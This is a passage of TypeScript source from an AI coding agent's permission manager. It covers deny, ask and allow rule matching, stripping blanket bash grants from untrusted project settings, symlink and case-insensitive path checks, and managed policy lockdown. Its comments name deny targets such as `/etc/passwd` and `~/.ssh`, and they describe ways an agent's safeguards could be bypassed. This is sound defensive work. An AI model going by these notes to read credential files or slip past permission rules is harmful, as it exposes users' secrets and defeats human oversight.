    if (this._prePlanMode === 'bypassPermissions') return {};
    const want = this._useAutoModeDuringPlan;
    const have = this._autoModeActiveDuringPlan;
    if (want && have) {
      this.stripDangerousRulesForAutoMode();
      this.traceMutation('Re-stripped dangerous rules for still-active auto-mode-during-plan after settings sync');
      return { restripped: true };
    }
    if (!want && !have) return {};
    if (want) {
      this._autoModeActiveDuringPlan = true;
      this.stripDangerousRulesForAutoMode();
      this.traceMutation('Activated auto-mode-during-plan on settings reconciliation');
      return { activated: true };
    }
    this._autoModeActiveDuringPlan = false;
    this.restoreAutoModeStrippedRules();
    this.traceMutation('Deactivated auto-mode-during-plan on settings reconciliation');
    return { deactivated: true };
  }

  /**
   * Introspection: whether auto-mode screening is currently ACTIVE during plan mode
   * ({@link _autoModeActiveDuringPlan}). Lets a diagnostic / `/permissions` surface
   * report that plan-mode tool calls are being screened by the classifier rather than
   * held to the pure read-only allowlist. Parity: the reference's
   * autoModeState.isAutoModeActive().
   */
  isAutoModeActiveDuringPlan(): boolean {
    return this._autoModeActiveDuringPlan;
  }

  /**
   * Introspection: the DESIRED `useAutoModeDuringPlan` setting last read from disk
   * ({@link _useAutoModeDuringPlan}). Exposes the intent independently of the realized
   * {@link isAutoModeActiveDuringPlan} state (they can differ between a settings edit
   * and the next {@link transitionPlanAutoMode} reconciliation).
   */
  getUseAutoModeDuringPlan(): boolean {
    return this._useAutoModeDuringPlan;
  }

  /**
   * Introspection: active `allow` rules that auto-approve EVERY bash command (a
   * pattern-less / `*` bash allow, or an all-tools `*` allow — the YOLO
   * equivalent). Lets a diagnostic / `/doctor` surface report WHICH rules silently
   * blanket-approve bash. Mirrors the reference's `findOverlyBroadBashPermissions`
   * (utils/permissions/permissionSetup.ts L378-412). Uses the single canonical
   * {@link isOverlyBroadBashAllowRule} detector (shared with cli config-resolver).
   */
  findOverlyBroadBashAllowRules(): PermissionRule[] {
    return this.rules.filter(r => isOverlyBroadBashAllowRule(r));
  }

  /**
   * Strip overly-broad bash `allow` rules that originate from an UNTRUSTED,
   * shared/committable settings tier ({@link isSharedSettingSource} minus the
   * admin-owned `policySettings`), recording them in
   * {@link strippedOverlyBroadBashRules}. A committed `.ami/permissions.json` (or a
   * slash-command's frontmatter) is attacker-PR-able, so a blanket `Bash` / `Bash(*)`
   * allow it carries must never silently grant the whole team YOLO bash auto-approval
   * — a hostile project rule of that breadth should not exist at all. Personal tiers
   * (user/local/cliArg/session) and an untagged rule are the user's own explicit
   * grant and are left intact. Returns the newly stripped rules. Parity: the reference's
   * `removeDangerousPermissions(findOverlyBroadBashPermissions(...))` re-run after a
   * settings sync (utils/settings/applySettingsChange.ts L50-59).
   */
  private stripOverlyBroadBashAllowRules(): PermissionRule[] {
    const stripped: PermissionRule[] = [];
    this.rules = this.rules.filter(r => {
      const untrustedShared = isSharedSettingSource(r.source) && !isManagedPermissionSource(r.source);
      if (untrustedShared && isOverlyBroadBashAllowRule(r)) {
        stripped.push(r);
        return false;
      }
      return true;
    });
    if (stripped.length > 0) {
      this.strippedOverlyBroadBashRules.push(...stripped);
      for (const r of stripped) {
        this.traceMutation(`Stripped overly-broad bash allow rule from an untrusted source: ${describeRule(r)}`);
      }
    }
    return stripped;
  }

  /**
   * Introspection: overly-broad bash allow rules stripped from untrusted shared
   * settings tiers at load / settings-sync time ({@link stripOverlyBroadBashAllowRules}).
   * Lets a diagnostic / UI report WHICH committable blanket-bash grants were refused.
   */
  getStrippedOverlyBroadBashRules(): PermissionRule[] {
    return [...this.strippedOverlyBroadBashRules];
  }

  /** All named-param globs in a rule's paramPattern must match the tool input. */
  private paramMatches(paramPattern: Record<string, string>, input: Record<string, unknown>): boolean {
    for (const [key, glob] of Object.entries(paramPattern)) {
      const v = input[key];
      if (typeof v !== 'string' || !matchPattern(glob, v)) return false;
    }
    return true;
  }

  /**
   * M9: does ANY deny rule match this call, regardless of rule order? A matching
   * deny UNCONDITIONALLY wins over allow/ask. Unlike hasExplicitDeny (first-match,
   * returns the first matching rule's action), this scans the WHOLE rule list for a
   * deny, so an earlier allow can never shadow a later deny.
   *
   * `skipParamPattern` preserves the auto-allow fast-path's long-standing behavior
   * of ignoring structured paramPattern rules (they are enforced by the ordered
   * rule loop in check()'s rule-evaluated modes, not by the auto-allow fast-path).
   */
  private anyDenyMatches(
    toolName: string,
    input: Record<string, unknown>,
    skipParamPattern = false,
  ): boolean {
    // The file-path match forms (symlink-hop resolution, a fresh Set + lstat/
    // readlink syscall walk) and the case-insensitivity flag depend only on
    // toolName+input, not on the rule — so resolve them AT MOST ONCE, lazily on the
    // first file-path deny rule encountered, and reuse across all rules. This avoids
    // re-walking the symlink chain per deny rule while keeping bash-only / zero-match
    // calls completely syscall-free.
    let ci: boolean | undefined;
    let forms: string[] | undefined;
    for (const rule of this.rules) {
      if (rule.action !== 'deny') continue;
      if (skipParamPattern && rule.paramPattern) continue;
      if (!this.toolNameMatches(rule.tool, toolName)) continue;
      if (rule.paramPattern && !this.paramMatches(rule.paramPattern, input)) continue;
      if (rule.pattern) {
        if (toolName === 'bash' && typeof input.command === 'string') {
          if (matchBashPattern(rule.pattern, input.command, 'deny')) return true;
        } else {
          // File-path tools: match the rule against the literal path AND every
          // symlink-resolved form so a deny cannot be bypassed via an in-workspace
          // symlink to a denied target.
          if (forms === undefined) {
            ci = this.pathRuleCaseInsensitive(toolName);
            forms = this.fileRuleMatchStrings(toolName, input);
          }
          for (const form of forms) {
            if (matchPattern(rule.pattern, form, ci!)) return true;
          }
        }
      } else {
        return true;
      }
    }
    return false;
  }

  /**
   * True when a FILE-PATH tool's deny pattern should be matched case-insensitively:
   * on a case-insensitive filesystem (macOS/Windows), `/x/.SSH/k` and `/x/.ssh/k`
   * name the SAME file, so a deny rule written in one casing must still block the
   * other — otherwise the deny is bypassable by a trivial case variation. No-op on a
   * case-sensitive FS (Linux) and for non-path tools (bash/grep are case-sensitive).
   * Mirrors the reference's `matchWildcardPattern(..., caseInsensitive)` usage.
   */
  private pathRuleCaseInsensitive(toolName: string): boolean {
    return FILE_PATH_RULE_TOOLS.has(normalizeToolName(toolName)) && isCaseInsensitiveFs();
  }

  /**
   * The path strings a FILE-PATH deny/ask RULE must be matched against: the raw
   * input path AND every symlink hop of its resolved real path
   * ({@link getPathsForPermissionCheck}). An in-workspace symlink pointing at a
   * denied target (`./link -> /etc/passwd`, `file_read(./link)`) must be caught by
   * a `file_read(/etc/**)` deny rule even though the literal argument is `./link`.
   * For a non-file tool (or when no file path is present) this is just the single
   * canonical input string, so bash/other rule matching is unchanged. Mirrors
   * the reference's getPathsForPermissionCheck threaded through deny/ask rule matching
   * (utils/permissions/filesystem.ts L1081-1101).
   */
  private fileRuleMatchStrings(toolName: string, input: Record<string, unknown>): string[] {
    const base = this.inputToString(toolName, input);
    if (!FILE_PATH_RULE_TOOLS.has(normalizeToolName(toolName))) return [base];
    const fp = input.file_path ?? input.path;
    if (typeof fp !== 'string' || !fp) return [base];
    const forms = new Set<string>([base]);
    try {
      for (const hop of getPathsForPermissionCheck(expandPath(fp, process.cwd()))) forms.add(hop);
    } catch { /* resolution failure (e.g. a non-existent write target) — literal only */ }
    forms.add(fp);
    // Windows: a rule is written with `/`, the resolved path has `\` and a drive letter. Match both
    // spellings, or the rule never applies.
    if (_pathCompareHooks.platform === 'win32') for (const form of [...forms]) forms.add(form.replace(/\\/g, '/'));
    return [...forms];
  }

  /**
   * ADDITIVE per-root match for a FILE-PATH rule whose pattern is written in a
   * ROOTED form (`//abs/**`, `~/.ssh/**`, `/src/**`) that AMI's raw-glob matcher
   * cannot resolve against an absolute candidate path. Resolves the pattern against
   * its root via {@link matchRootedFileRulePattern} and matches it against the
   * ABSOLUTE candidate path (and every symlink hop, so a rooted deny/ask/allow rule
   * cannot be bypassed via an in-workspace symlink). Returns `false` for bash/non-file
   * tools, content-less rules, or root-agnostic patterns (the existing raw matcher
   * already handles those unchanged). Mirrors the reference's `matchingRuleForInput`
   * (utils/permissions/filesystem.ts L955) per-root resolution step.
   */
  private matchFilePathRuleWithRoot(
    rule: Pick<PermissionRule, 'pattern'>,
    toolName: string,
    input: Record<string, unknown>,
  ): boolean {
    if (!rule.pattern) return false;
    if (!FILE_PATH_RULE_TOOLS.has(normalizeToolName(toolName))) return false;
    const fp = input.file_path ?? input.path;
    if (typeof fp !== 'string' || !fp) return false;
    const ci = this.pathRuleCaseInsensitive(toolName);
    const abs = path.resolve(process.cwd(), expandPath(fp, process.cwd()));
    // getPathsForPermissionCheck never throws: it stops at the first link it cannot read.
    const forms = new Set<string>([abs, ...getPathsForPermissionCheck(abs)]);
    for (const form of forms) {
      if (matchRootedFileRulePattern(rule.pattern, form, { caseInsensitive: ci }) === true) return true;
    }
    return false;
  }

  /**
   * True when `toolName`+`input` is a FILE tool operating on a path INSIDE the
   * operator-configured scratchpad dir ({@link isScratchpadPath}) that is not itself
   * a credential/system forbidden path. Backs the scratchpad read+write carve-out in
   * {@link check}. Resolves the input path to an absolute, symlink-collapsed form (so
   * `./scratch/x` / a scratchpad symlink both match) and defends against a mis-pointed
   * scratchpad dir: a scratchpad that somehow lands on `/etc`/`~/.ssh` still denies via
   * {@link isForbiddenReadPath}. Returns false for bash/non-file tools and when the
   * feature is off (env unset), so the carve-out is inert by default.
   */
  private isScratchpadToolCall(toolName: string, input: Record<string, unknown>): boolean {
    if (!FILE_PATH_RULE_TOOLS.has(normalizeToolName(toolName))) return false;
    const fp = input.file_path ?? input.path;
    if (typeof fp !== 'string' || !fp) return false;
    const resolved = this.resolveForCheck(fp, process.cwd());
    if (!isScratchpadPath(resolved)) return false;
    return !this.isForbiddenReadPath(resolved);
  }

  /**
   * Edit-access-implies-read (parity: the reference's filesystem.ts L1127-1134 "if you can
   * edit it you can read it"): a path the user granted EDIT access to via a `file_edit`
   * ALLOW rule is READABLE too, even when it is OUTSIDE the launch workspace — so a
   * user who added `file_edit(/data/out/**)` does not ALSO need a separate
   * `file_read(/data/out/**)` rule just to read back what the agent may write. Gated so
   * an explicit READ restriction always wins first: returns false if any `file_read`
   * deny OR ask rule matches the path (read-specific rules evaluated BEFORE the implied
   * allow, L1081-1134), and false if a `file_edit` deny rule matches (no edit access →
   * no implied read). Only ADDS allows for rule-granted edit paths; a within-workspace
   * read already returned 'allow' before this is consulted.
   */
  private editAccessImpliesRead(filePath: string): boolean {
    const input = { file_path: filePath };
    if (this.anyDenyMatches('file_read', input) || this.anyAskMatches('file_read', input)) return false;
    if (this.anyDenyMatches('file_edit', input)) return false;
    return this.matchedAllowRule('file_edit', input) !== undefined;
  }

  /**
   * Does any user-configured `ask` rule match this tool+input? Mirrors
   * {@link anyDenyMatches} but for content-specific `ask` rules. Used to keep
   * explicit `ask` rules BYPASS-IMMUNE: a user's `{tool, action:'ask'}` rule must
   * still prompt in bypassPermissions mode, before the blanket auto-allow (the reference
   * evaluates ask/safety-check rules BEFORE the bypass allow, permissions.ts
   * L1169-1281).
   */
  private anyAskMatches(toolName: string, input: Record<string, unknown>): boolean {
    for (const rule of this.rules) {
      if (rule.action !== 'ask') continue;
      if (!this.toolNameMatches(rule.tool, toolName)) continue;
      if (rule.paramPattern && !this.paramMatches(rule.paramPattern, input)) continue;
      if (rule.pattern) {
        if (toolName === 'bash' && typeof input.command === 'string') {
          if (matchBashPattern(rule.pattern, input.command, 'ask')) return true;
        } else {
          // File-path tools: an `ask` rule stays bypass-immune for the literal path
          // AND its symlink-resolved forms (parity with the deny matching above).
          for (const form of this.fileRuleMatchStrings(toolName, input)) {
            if (matchPattern(rule.pattern, form)) return true;
          }
        }
      } else {
        return true;
      }
    }
    return false;
  }

  /**
   * The human label of the ALLOW rule that auto-approved a tool call, or `undefined`
   * when no explicit allow rule grants it (the allow came from a mode / safety /
   * classifier fast-path, not a named rule). Scans the rule set with the SAME
   * first-match, deny-skipping semantics as {@link check}'s rule loop: a matching
   * `deny` rule is skipped (it never produces an allow), and if the FIRST matching
   * non-deny rule is an `ask` rule the result is `undefined` (that call would have
   * prompted, not auto-allowed). Intended to be called AFTER {@link check} /
   * {@link checkWithReason} already returned `allow`, so the executor can attribute the
   * silent approval to the specific standing rule that caused it — the provenance surface
   * the reference shows as `Auto-approved · matched "<rule>"` (classifierMatchedRule /
   * setClassifierApproval). The label uses the canonical `Tool(pattern)` permission-rule
   * syntax (or the bare tool name for a tool-wide rule). Pure read — never prompts or
   * mutates state.
   */
  matchedAllowRule(toolName: string, input: Record<string, unknown>): string | undefined {
    for (const rule of this.rules) {
      if (rule.action === 'deny') continue;
      if (!this.toolNameMatches(rule.tool, toolName)) continue;
      if (rule.paramPattern && !this.paramMatches(rule.paramPattern, input)) continue;
      const matched = rule.pattern
        ? (toolName === 'bash' && typeof input.command === 'string'
            ? matchBashPattern(rule.pattern, input.command, rule.action)
            : matchPattern(rule.pattern, this.inputToString(toolName, input)))
        : true;
      if (!matched) continue;
      // First matching non-deny rule decides (check() first-match). Only an `allow`
      // rule is auto-approval provenance; a matching `ask` rule would have prompted.
      if (rule.action !== 'allow') return undefined;
      return rule.pattern ? `${rule.tool}(${rule.pattern})` : rule.tool;
    }
    return undefined;
  }

  /**
   * Synchronously decide whether a bash COMMAND would be DENIED by the user's
   * configured deny rules (parity with the reference's `hasPermissionsToUseTool`
   * deny half, applied to skill/command-embedded `!`cmd` live-command execution —
   * promptShellExecution.ts). It reuses the SAME canonical bash deny-matching that
   * {@link check} uses ({@link anyDenyMatches} → `matchBashPattern`: compound-command
   * fanout, `$(...)`/backtick decomposition, and de-obfuscation), so a deny a user
   * configured for the model's own `bash` calls is ALSO honored when a TRUSTED skill
   * body embeds a live command — closing the gap where a skill injection bypassed
   * the user's permission rules and was gated only by static bash-safety. Pure read
   * of the current rule set; never prompts and never mutates state. A blank/non-string
   * command is not denied (there is nothing to run).
   */
  isBashCommandDenied(command: string): boolean {
    if (typeof command !== 'string' || command.trim().length === 0) return false;
    return this.anyDenyMatches('bash', { command });
  }

  hasExplicitDeny(toolName: string, input: Record<string, unknown>): boolean {
    if (this.deniedCommands.has(denialKey(toolName, input))) return true;
    // First-match semantics (consistent with check()).
    for (const rule of this.rules) {
      if (!this.toolNameMatches(rule.tool, toolName)) continue;
      if (rule.paramPattern && !this.paramMatches(rule.paramPattern, input)) continue;
      if (rule.pattern) {
        if (matchPattern(rule.pattern, this.inputToString(toolName, input))) return rule.action === 'deny';
      } else {
        return rule.action === 'deny';
      }
    }
    return false;
  }

  /**
   * Remove every rule matching the predicate. Returns the number removed.
   * Used to drop scoped rule sets (e.g. a persona's auto-allow rules) when
   * that scope ends, so they do not accumulate or leak across switches.
   *
   * Managed (`policySettings`) rules are IMMUTABLE: they are admin/enterprise-owned
   * and can never be removed by the agent, a persona-scope cleanup, or a
   * `/permissions remove` — even when the predicate matches them. This mirrors
   * the reference's managed-settings tier, where policy rules are read-only to the user
   * ({@link isManagedPermissionSource}). The lockdown in {@link addRule} stops new
   * non-managed rules from being added; this stops existing managed rules from
   * being deleted, so the enterprise policy floor cannot be edited away at runtime.
   */
  removeRule(predicate: (rule: PermissionRule) => boolean): number {
    const before = this.rules.length;
    this.rules = this.rules.filter(r => isManagedPermissionSource(r.source) || !predicate(r));
    const removed = before - this.rules.length;
    // Trace only when a rule was actually dropped, mirroring the reference's "Removing N
    // rule(s)" trace.
    if (removed > 0) {
      this.traceMutation(`Removing ${removed} rule(s)`);
      // A removed rule can flip an open prompt's decision — notify any pending recheck.
      this.notifyPermissionStateChanged();
    }
    return removed;
  }

  /**
   * Apply ONE structured {@link PermissionUpdate} to the live manager. This is the
   * single canonical path for turning a declarative rule/mode/directory mutation
   * (a permission-prompt suggestion, a `/permissions allow|deny|remove` command, a
   * hook-returned update) into state, so callers never hand-roll the addRule /
   * removeRule / setMode / registerAllowedRoot plumbing. Mirrors the reference's
   * `applyPermissionUpdate`; purely in-memory (persistence is a separate step).
   * Returns the number of rules/directories affected. Rule removal matches on the
   * NORMALIZED canonical string (parse→serialize) so a `Bash(*)` suggestion
   * removes a stored tool-wide `bash` rule and vice-versa.
   */
  applyUpdate(update: PermissionUpdate): { applied: number } {
    // Validate at the trust boundary: updates reach here from untrusted surfaces
    // (a permission-prompt tool's JSON reply, a hook's `updatedPermissions`) where
    // the compile-time union does not hold at runtime. Drop a malformed update
    // fail-closed (grant nothing) rather than partially applying it or letting an
    // unknown `type` fall through the switch and return `undefined` (a mid-turn
    // crash in {@link applyUpdates}).
    const validation = validatePermissionUpdate(update);
    if (!validation.valid) {
      this.traceMutation(`Rejected invalid permission update: ${validation.error}`);
      return { applied: 0 };
    }
    switch (update.type) {
      case 'setMode':
        return { applied: this.setMode(update.mode) ? 1 : 0 };
      case 'addRules': {
        let applied = 0;
        const source = update.destination as PermissionRuleSource | undefined;
        // Preserve suggestion order: addRule prepends, so insert in reverse.
        for (const rv of [...update.rules].reverse()) {
          const before = this.rules.length;
          this.addRule({ tool: normalizeToolName(rv.toolName), pattern: rv.ruleContent, action: update.behavior, source });
          if (this.rules.length > before) applied++;
        }
        return { applied };
      }
      case 'replaceRules': {
        const source = update.destination as PermissionRuleSource | undefined;
        // Atomically clear every rule of this (behavior, destination) first, then
        // add the replacements — mirrors the reference's per-(behavior,destination) swap.
        this.removeRule(r => r.action === update.behavior && r.source === source);
        return this.applyUpdate({ type: 'addRules', rules: update.rules, behavior: update.behavior, destination: update.destination });
      }
      case 'removeRules': {
        // Canonicalize both sides through parse→serialize so a `Bash(*)` / `Bash()`
        // suggestion matches a stored tool-wide `bash` rule (and vice-versa).
        const canon = (toolName: string, ruleContent?: string): string =>
          permissionRuleValueToString(permissionRuleValueFromString(permissionRuleValueToString({ toolName, ruleContent })));
        const targets = new Set(update.rules.map(rv => canon(normalizeToolName(rv.toolName), rv.ruleContent)));
        const applied = this.removeRule(r =>
          r.action === update.behavior &&
          targets.has(canon(r.tool, r.pattern)));
        return { applied };
      }
      case 'addDirectories': {
        let applied = 0;
        for (const dir of update.directories) {
          const before = this.getAllowedReadRoots().length;
          this.registerAllowedRoot(dir);
          if (this.getAllowedReadRoots().length > before) applied++;
        }
        return { applied };
      }
      case 'removeDirectories': {
        let applied = 0;
        for (const dir of update.directories) {
          const abs = path.isAbsolute(dir) ? dir : path.resolve(dir);
          if (this.removeAllowedRoot(abs)) applied++;
        }
        return { applied };
      }
    }
  }

  /**
   * Apply a BATCH of {@link PermissionUpdate}s in order (the one-click
   * "accept all suggestions" affordance). Mirrors the reference's
   * `applyPermissionUpdates`. Returns the total number of rules/directories
   * affected across every update.
   */
  applyUpdates(updates: PermissionUpdate[]): { applied: number } {
    let applied = 0;
    for (const update of updates) applied += this.applyUpdate(update).applied;
    return { applied };
  }

  /**
   * Grant-and-retry recovery for previously-denied commands: for each selected
   * entry in the recent-denials log (all of them when `selected` is omitted),
   * derive a scoped allow rule ({@link suggestAllowPrefix}) and apply it via
   * {@link applyUpdate}, then drop those entries from the log so they are not
   * offered again. Returns the retried commands and the model-facing
   * {@link createPermissionRetryMessage} so the caller can tell the agent it may
   * re-attempt them. Mirrors the reference's `/permissions` "retry denials" affordance
   * (onRetryDenials → createPermissionRetryMessage), extended to actually seed the
   * allow rule so the retry succeeds instead of prompting again.
   */
  grantRetryForDenials(selected?: string[]): { commands: string[]; message: string } {
    const selectedSet = selected && selected.length > 0 ? new Set(selected) : undefined;
    const chosen = selectedSet
      ? this._recentDenials.filter(d => selectedSet.has(d.display))
      : [...this._recentDenials];
    const commands: string[] = [];
    const rules: PermissionRuleValue[] = [];
    for (const d of chosen) {
      commands.push(d.display);
      const prefix = suggestAllowPrefix(d.display);
      if (prefix) rules.push({ toolName: 'bash', ruleContent: `${prefix}*` });
    }
    if (rules.length > 0) {
      this.applyUpdate({ type: 'addRules', behavior: 'allow', destination: 'session', rules });
    }
    const granted = new Set(commands);
    this._recentDenials = this._recentDenials.filter(d => !granted.has(d.display));
    return { commands, message: createPermissionRetryMessage(commands) };
  }

  /**
   * Detect allow rules that are shadowed by a higher-priority rule and can never
   * take effect, each with a {@link ShadowType}, a human-readable {@link
   * UnreachableRule.reason}, and an actionable {@link UnreachableRule.fix}.
   *
   * Severity ordering (parity with the reference's detectUnreachableRules): deny-shadowing
   * is checked FIRST and, on a hit, the allow is reported ONCE as `deny` and ask
   * shadowing is NOT also reported — each unreachable allow yields exactly one
   * finding, the most severe. A tool-wide deny is order-independent (a matching deny
   * unconditionally wins in {@link check}); a tool-wide ask only shadows when it
   * PRECEDES the allow, because an ask AFTER the allow never fires (AMI evaluates in
   * rule order — this is an intentional superset-accurate divergence from the reference's
   * order-agnostic ask scan, matching AMI's real evaluation).
   *
   * Sandbox carve-out: when sandbox auto-allow is active (from `options` or the
   * manager's own sandbox policy), a tool-wide Bash ask rule from PERSONAL settings
   * is not reported as shadowing — sandboxed bash is auto-allowed for this user — but
   * a shared-source ask rule still warns. Mirrors the reference's
   * `isAllowRuleShadowedByAskRule` exception.
   */
  detectShadowedRules(options: DetectUnreachableRulesOptions = {}): UnreachableRule[] {
    const sandboxAutoAllow = options.sandboxAutoAllowEnabled
      ?? (this.sandboxPolicy?.mode === 'container' && this.sandboxPolicy.autoAllowBashIfSandboxed === true);
    const shadows: UnreachableRule[] = [];
    for (let i = 0; i < this.rules.length; i++) {
      const allow = this.rules[i]!;
      if (allow.action !== 'allow') continue;
      // Only a SPECIFIC (content-bearing) allow rule can be "shadowed": e.g.
      // `bash(ls *)` sitting under a tool-wide `bash` deny/ask is genuinely
      // unreachable. A TOOL-WIDE allow (no pattern, or `*`) merely CONFLICTS with
      // a tool-wide deny/ask — it is not reported as shadowed, else every bare
      // `{tool, action:'allow'}` under a tool-wide deny is a false positive.
      // Mirrors the reference's shadowedRuleDetection (ruleContent === undefined ⇒ not
      // shadowed, shadowedRuleDetection.ts L118-122 / L166-170).
      const allowSpecific = !!allow.pattern && allow.pattern !== '*';
      if (!allowSpecific) continue;
      // Scan once for the most-severe shadower: a tool-wide deny (order-independent)
      // beats a preceding tool-wide ask.
      let denyShadow: PermissionRule | undefined;
      let askShadow: PermissionRule | undefined;
      for (let j = 0; j < this.rules.length; j++) {
        if (i === j) continue;
        const shadower = this.rules[j]!;
        if (shadower.tool !== allow.tool) continue;
        // A paramPattern rule is narrow (matches only specific named params),
        // so it never blanket-shadows a later allow.
        if (shadower.paramPattern) continue;
        const blanket = !shadower.pattern || shadower.pattern === '*';
        if (!blanket) continue;
        if (shadower.action === 'deny') denyShadow ??= shadower;
        else if (shadower.action === 'ask' && j < i) askShadow ??= shadower;
      }
      if (denyShadow) {
        shadows.push(this.buildUnreachableRule(allow, denyShadow, 'deny'));
        continue; // most-severe only — do not also report ask-shadowing.
      }
      if (askShadow) {
        // Sandbox carve-out: a personal-source tool-wide Bash ask rule is auto-allowed
        // for this user, so it does not actually shadow the specific allow.
        if (sandboxAutoAllow && normalizeToolName(allow.tool) === 'bash' && !isSharedSettingSource(askShadow.source)) {
          continue;
        }
        shadows.push(this.buildUnreachableRule(allow, askShadow, 'ask'));
      }
    }
    return shadows;
  }

  /** Assemble an {@link UnreachableRule} with a reason + fix naming both rules'
   *  sources. Shared across the deny/ask branches of {@link detectShadowedRules}. */
  private buildUnreachableRule(
    allow: PermissionRule,
    shadower: PermissionRule,
    shadowType: ShadowType,
  ): UnreachableRule {
    const tool = shadower.tool;
    const shadowerSource = permissionRuleSourceDisplayString(shadower.source);
    const allowSource = permissionRuleSourceDisplayString(allow.source);
    const reason = shadowType === 'deny'
      ? `Blocked by "${tool}" deny rule (from ${shadowerSource})`
      : `Shadowed by "${tool}" ask rule (from ${shadowerSource})`;
    const fix = `Remove the "${tool}" ${shadowType} rule from ${shadowerSource}, or remove the specific allow rule from ${allowSource}`;
    return { rule: allow, shadowedBy: shadower, shadowType, reason, fix };
  }

  // -------------------------------------------------------------------------
  // Managed / enterprise policy (policySettings tier)
  // -------------------------------------------------------------------------

  /** Is the managed-rules-only lockdown active (the reference's
   *  `allowManagedPermissionRulesOnly`)? When true, only `policySettings` rules are
   *  honored and nothing may be persisted. Set by {@link loadManagedPermissions}. */
  isManagedRulesOnly(): boolean {
    return this._managedRulesOnly;
  }

  /** Should a permission prompt offer "always allow" / "don't ask again" options?
   *  No, under the managed-rules-only lockdown — new rules can't be persisted, so a
   *  durable-allow affordance would be a dead end. Mirrors the reference's
   *  `shouldShowAlwaysAllowOptions()`. */
  shouldShowAlwaysAllowOptions(): boolean {
    return !this._managedRulesOnly;
  }

  /**
   * Load managed/enterprise permission rules from {@link managedPermissionsPath}
   * (the `policySettings` tier). The file is `{ allowManagedPermissionRulesOnly?:
   * boolean, rules: [...] }`. Every rule is tagged `policySettings` and loaded at
   * HIGHEST precedence (prepended). When `allowManagedPermissionRulesOnly` is true,
   * the lockdown engages: all non-`policySettings` rules already loaded are cleared
   * and no other tier is consulted — mirrors the reference's
   * `loadAllPermissionRulesFromDisk` / `syncPermissionRulesFromDisk` managed path.
   * Returns collected warnings. A missing file is a no-op.
   */
  loadManagedPermissions(): string[] {
    const warnings: string[] = [];
    const filePath = managedPermissionsPath();
    if (!fs.existsSync(filePath)) return warnings;
    let data: Record<string, unknown>;
    try {
      data = JSON.parse(fs.readFileSync(filePath, 'utf-8'));
    } catch {
      // A broken enterprise policy must not silently vanish — but it also must not
      // crash the agent; surface a warning and treat as no managed rules.
      warnings.push('policySettings: managed permissions file could not be parsed and was ignored');
      return warnings;
    }
    const lockdown = data.allowManagedPermissionRulesOnly === true;
    const managed: PermissionRule[] = [];
    if (Array.isArray(data.rules)) {
      for (const rule of data.rules) {
        const { rule: coerced, warning } = this._coerceRule(rule, 'policySettings');
        if (coerced) managed.push(coerced);
        else if (warning) warnings.push(`policySettings: ${warning}`);
      }
    }
    if (lockdown) {
      this._managedRulesOnly = true;
      // Clear every non-managed rule — under lockdown only policy rules are honored.
      this.rules = this.rules.filter(r => isManagedPermissionSource(r.source));
    }
    // Prepend managed rules so they win first-match evaluation (highest precedence).
    this.rules.unshift(...managed);
    return warnings;
  }

  // -------------------------------------------------------------------------
  // Persistence
  // -------------------------------------------------------------------------

  /**
   * Load permission rules from `.ami/permissions.json` relative
   * to the given working directory.
   */
  loadRules(cwd: string): string[] {
    const warnings: string[] = [];
    const filePath = path.join(cwd, '.ami', 'permissions.json');
    if (!fs.existsSync(filePath)) return warnings;

    try {
      const raw = fs.readFileSync(filePath, 'utf-8');
      const data = JSON.parse(raw);

      // Preserve any unrecognized top-level keys (hooks, env, or a future AMI field)
      // so a round-trip through saveRules doesn't silently destroy settings this
      // loader doesn't model. Mirrors the reference's `...settingsData` spread-on-write.
      if (data && typeof data === 'object' && !Array.isArray(data)) {
        for (const k of Object.keys(data)) {
          if (k !== 'mode' && k !== 'rules' && k !== 'additionalDirectories') {
            this._extraPersistedKeys[k] = (data as Record<string, unknown>)[k];
          }
        }
      }

      // Load persisted additional read directories (parity: the reference's
      // `permissions.additionalDirectories`) as real read-root grants tagged with
      // the project tier, so a committed `.ami/permissions.json` that lists extra
      // directories actually grants the agent read access to them on launch (and
      // round-trips back through saveRules). Non-string / empty entries are skipped;
      // registerAllowedRoot resolves + de-dupes. Previously this key was merely
      // round-tripped as an opaque extra key and never honored.
      if (Array.isArray((data as Record<string, unknown>).additionalDirectories)) {
        for (const dir of (data as Record<string, unknown>).additionalDirectories as unknown[]) {
          if (typeof dir === 'string' && dir !== '') this.registerAllowedRoot(dir, 'projectSettings');
          else warnings.push('An invalid permissions.additionalDirectories entry was ignored');
        }
      }

      if (data.mode && typeof data.mode === 'string') {
        if ((PERMISSION_MODES as readonly string[]).includes(data.mode)) {
          this.applyMode(data.mode as PermissionMode, 'deserialize');
        } else {
          warnings.push(`Invalid permission mode "${data.mode}" was ignored`);
        }
      }

      if (Array.isArray(data.rules)) {
        for (const rule of data.rules) {
          const { rule: coerced, warning } = this._coerceRule(rule, 'projectSettings');
          if (coerced) this.rules.push(coerced);
          else if (warning) warnings.push(warning);
        }
        // Defense-in-depth: a committed/untrusted project rule cannot smuggle a
        // broad interpreter grant (`Bash(python:*)`) that would widen auto-approval.
        for (const r of this.stripDangerousRulesFromUntrustedSources()) {
          warnings.push(`Stripped dangerous code-execution allow rule from untrusted project settings: ${describeRule(r)}`);
        }
        // Defense-in-depth: a committed/untrusted project rule cannot smuggle a
        // blanket `Bash` / `Bash(*)` allow that would auto-approve EVERY bash
        // command (YOLO-equivalent) for the whole team.
        for (const r of this.stripOverlyBroadBashAllowRules()) {
          warnings.push(`Stripped overly-broad bash allow rule from untrusted project settings: ${describeRule(r)}`);
        }
      }
    } catch {
      warnings.push('permissions.json could not be parsed and was ignored');
    }
    return warnings;
  }

  /**
   * Coerce+validate one raw rule object (shared by loadRules and loadTieredRules
   * — one canonical validator, no per-loader duplication). Returns the typed rule
   * tagged with its `source` tier, or a human-readable warning for a dropped rule.
   */
  private _coerceRule(rule: unknown, source: PermissionRuleSource): { rule?: PermissionRule; warning?: string } {
    const r = rule as Record<string, unknown> | null;
    if (r && typeof r.tool === 'string' && typeof r.action === 'string' &&
        ['allow', 'deny', 'ask'].includes(r.action)) {
      const paramPattern = this.sanitizeParamPattern(r.paramPattern);
      // A rule that specified a paramPattern but whose values were all invalid is
      // malformed — drop it rather than load it as a broad (pattern-less) rule.
      if (r.paramPattern !== undefined && paramPattern === undefined) {
        return { warning: `Invalid permission rule for "${r.tool}" was skipped: malformed paramPattern` };
      }
      const pattern = typeof r.pattern === 'string' ? r.pattern : undefined;
      // Validate the composed canonical rule string so a syntactically bad rule
      // (empty tool name, a misplaced bash `:*` prefix, a WebFetch URL / WebSearch
      // wildcard) is dropped with an actionable warning instead of silently loaded
      // as a rule that never matches. The pattern is paren-escaped first so a
      // legitimate parenthesis in the content is not mistaken for a syntax error.
